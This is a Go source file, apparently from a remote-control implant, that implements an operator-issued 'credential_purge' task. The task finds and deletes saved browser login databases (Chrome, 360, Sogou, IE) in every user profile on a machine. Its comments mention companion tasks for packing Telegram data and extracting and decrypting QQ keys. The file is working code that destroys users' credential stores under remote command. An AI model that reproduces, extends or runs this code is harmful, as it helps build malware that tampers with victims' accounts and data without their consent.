//go:build linux || windows || darwin
// +build linux windows darwin

package main

// credential_purge: delete credentials saved by listed client applications
// (360, chrome, ie, qq, skype, sogou, telegram or all). It removes the saved
// login data only — cookies, chat history and session material are untouched.
// Each target reports a before/after count so the operator can audit what the
// purge removed. This file holds the parser, the target table, and the shared
// account enumeration; the Windows deletion syscalls live in
// purge_creds_windows.go and the non-Windows stub in purge_creds_other.go.
// The optional "collection" module owns these files.

import (
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"sort"
	"strings"
)

// purgeTargets is the closed target set. "all" is a selector, not a target.
var purgeTargets = map[string]bool{
	"360": true, "chrome": true, "ie": true, "qq": true, "skype": true, "sogou": true, "telegram": true,
}

// parsePurgeTarget normalises the command. It accepts one target name or
// "all"; anything else is refused before any file is touched.
func parsePurgeTarget(command string) ([]string, error) {
	name := strings.ToLower(strings.TrimSpace(command))
	if name == "" {
		return nil, fmt.Errorf("credential_purge: target is required (360, chrome, ie, qq, skype, sogou, telegram, all)")
	}
	if name == "all" {
		out := make([]string, 0, len(purgeTargets))
		for t := range purgeTargets {
			out = append(out, t)
		}
		sort.Strings(out)
		return out, nil
	}
	if !purgeTargets[name] {
		return nil, fmt.Errorf("credential_purge: unknown target %q (want 360, chrome, ie, qq, skype, sogou, telegram, all)", name)
	}
	return []string{name}, nil
}

// purgeUserHomes returns every local profile directory (C:\Users\* on Windows,
// /home and /root on Linux, /Users on macOS) plus the current profile's home.
// Purging as SYSTEM must not silently target SYSTEM's own profile only.
func purgeUserHomes(goos string, getenv func(string) string) []string {
	var roots []string
	switch goos {
	case "windows":
		sysDrive := getenv("SystemDrive")
		if sysDrive == "" {
			sysDrive = "C:"
		}
		roots = append(roots, filepath.Join(sysDrive+`\`, "Users"))
	case "darwin":
		roots = append(roots, "/Users")
	default:
		roots = append(roots, "/home")
	}
	var out []string
	seen := map[string]bool{}
	add := func(p string) {
		if p == "" {
			return
		}
		key := strings.ToLower(filepath.Clean(p))
		if seen[key] {
			return
		}
		seen[key] = true
		out = append(out, p)
	}
	home := getenv("USERPROFILE")
	if home == "" {
		home = getenv("HOME")
	}
	add(home)
	if goos != "windows" {
		add("/root")
	}
	for _, root := range roots {
		entries, err := os.ReadDir(root)
		if err != nil {
			continue
		}
		for _, e := range entries {
			if !e.IsDir() {
				continue
			}
			name := strings.ToLower(e.Name())
			if name == "public" || name == "default" || name == "all users" || name == "default user" || strings.HasPrefix(name, "default") {
				continue
			}
			add(filepath.Join(root, e.Name()))
		}
	}
	sort.Strings(out)
	return out
}

// chromiumLoginDataFiles returns every candidate "Login Data" file for a home
// directory and one of the supported Chromium-family targets. Only existing
// profile databases are returned; missing trees simply produce no entries.
func chromiumLoginDataFiles(home, target string) []string {
	var bases []string
	switch target {
	case "chrome":
		bases = []string{filepath.Join(home, "AppData", "Local", "Google", "Chrome", "User Data")}
	case "360":
		bases = []string{
			filepath.Join(home, "AppData", "Roaming", "360se6", "User Data"),
			filepath.Join(home, "AppData", "Local", "360Chrome", "Chrome", "User Data"),
		}
	case "sogou":
		bases = []string{
			filepath.Join(home, "AppData", "Roaming", "SogouExplorer", "WebKit", "User Data"),
			filepath.Join(home, "AppData", "Local", "SogouExplorer", "User Data"),
		}
	}
	seen := map[string]bool{}
	var out []string
	add := func(p string) {
		if p == "" || seen[strings.ToLower(p)] {
			return
		}
		if _, err := os.Stat(p); err != nil {
			return
		}
		seen[strings.ToLower(p)] = true
		out = append(out, p)
	}
	for _, base := range bases {
		add(filepath.Join(base, "Default", "Login Data"))
		if entries, err := os.ReadDir(base); err == nil {
			for _, e := range entries {
				if !e.IsDir() || !strings.HasPrefix(e.Name(), "Profile ") {
					continue
				}
				add(filepath.Join(base, e.Name(), "Login Data"))
			}
		}
	}
	sort.Strings(out)
	return out
}

// purgeResult is one target's outcome row.
type purgeResult struct {
	Target   string `json:"target"`
	Removed  int    `json:"removed"`
	Failed   int    `json:"failed,omitempty"`
	Notes    string `json:"notes,omitempty"`
	Error    string `json:"error,omitempty"`
	Snapshot int    `json:"before,omitempty"`
}

// purgeCounts is the full JSON envelope for credential_purge.
type purgeCounts struct {
	Targets []purgeResult `json:"targets"`
	Total   int           `json:"removed_total"`
	Failed  int           `json:"failed_total,omitempty"`
}

// purgeCreds enumerates each target's stores, deletes the saved login records
// and reports per-target counts. It never touches cookies or history stores.
func purgeCreds(targets []string) (string, error) {
	res := purgeCounts{Targets: make([]purgeResult, 0, len(targets))}
	for _, target := range targets {
		row := purgeResult{Target: target}
		if target == "telegram" || target == "qq" {
			// These are handled by their own dedicated tasks (telegram_pack,
			// qq_key_extract/qq_decrypt); the purge table deliberately does not
			// delete chat history. Report that honestly.
			row.Notes = "no saved-login store known for this target; chat history and session data are never purged here"
			res.Targets = append(res.Targets, row)
			continue
		}
		removed, failed, before, notes, err := purgeTargetCreds(target) //nolint:staticcheck // dual-GOOS dispatch: non-Windows wrapper always errors; the error branch is live on Windows
		row.Removed, row.Failed, row.Snapshot, row.Notes = removed, failed, before, notes
		if err != nil { //nolint:staticcheck // dual-GOOS dispatch: the non-Windows stub always returns an error; the branch is live on Windows
			row.Error = err.Error()
		}
		res.Total += removed
		res.Failed += failed
		res.Targets = append(res.Targets, row)
	}
	payload, err := json.Marshal(res)
	if err != nil {
		return "", fmt.Errorf("credential_purge: encode result: %w", err)
	}
	return string(payload), nil
}

// purgeTargetCreds is implemented per platform (purge_creds_windows.go /
// purge_creds_other.go); the signature is shared here.
func purgeTargetCreds(target string) (removed, failed, before int, notes string, err error) { //nolint:staticcheck // SA4023: non-Windows platform wrapper always errors by design; the signature keeps the error return so the Windows implementation can report real failures
	return purgeTargetCredsPlatform(target)
}

func handleCredentialPurge(task Task, res *TaskResult) {
	targets, err := parsePurgeTarget(task.Command)
	if err != nil {
		res.Error = err.Error()
		return
	}
	out, err := purgeCreds(targets)
	if err != nil {
		res.Error = err.Error()
		return
	}
	res.Output = out
}
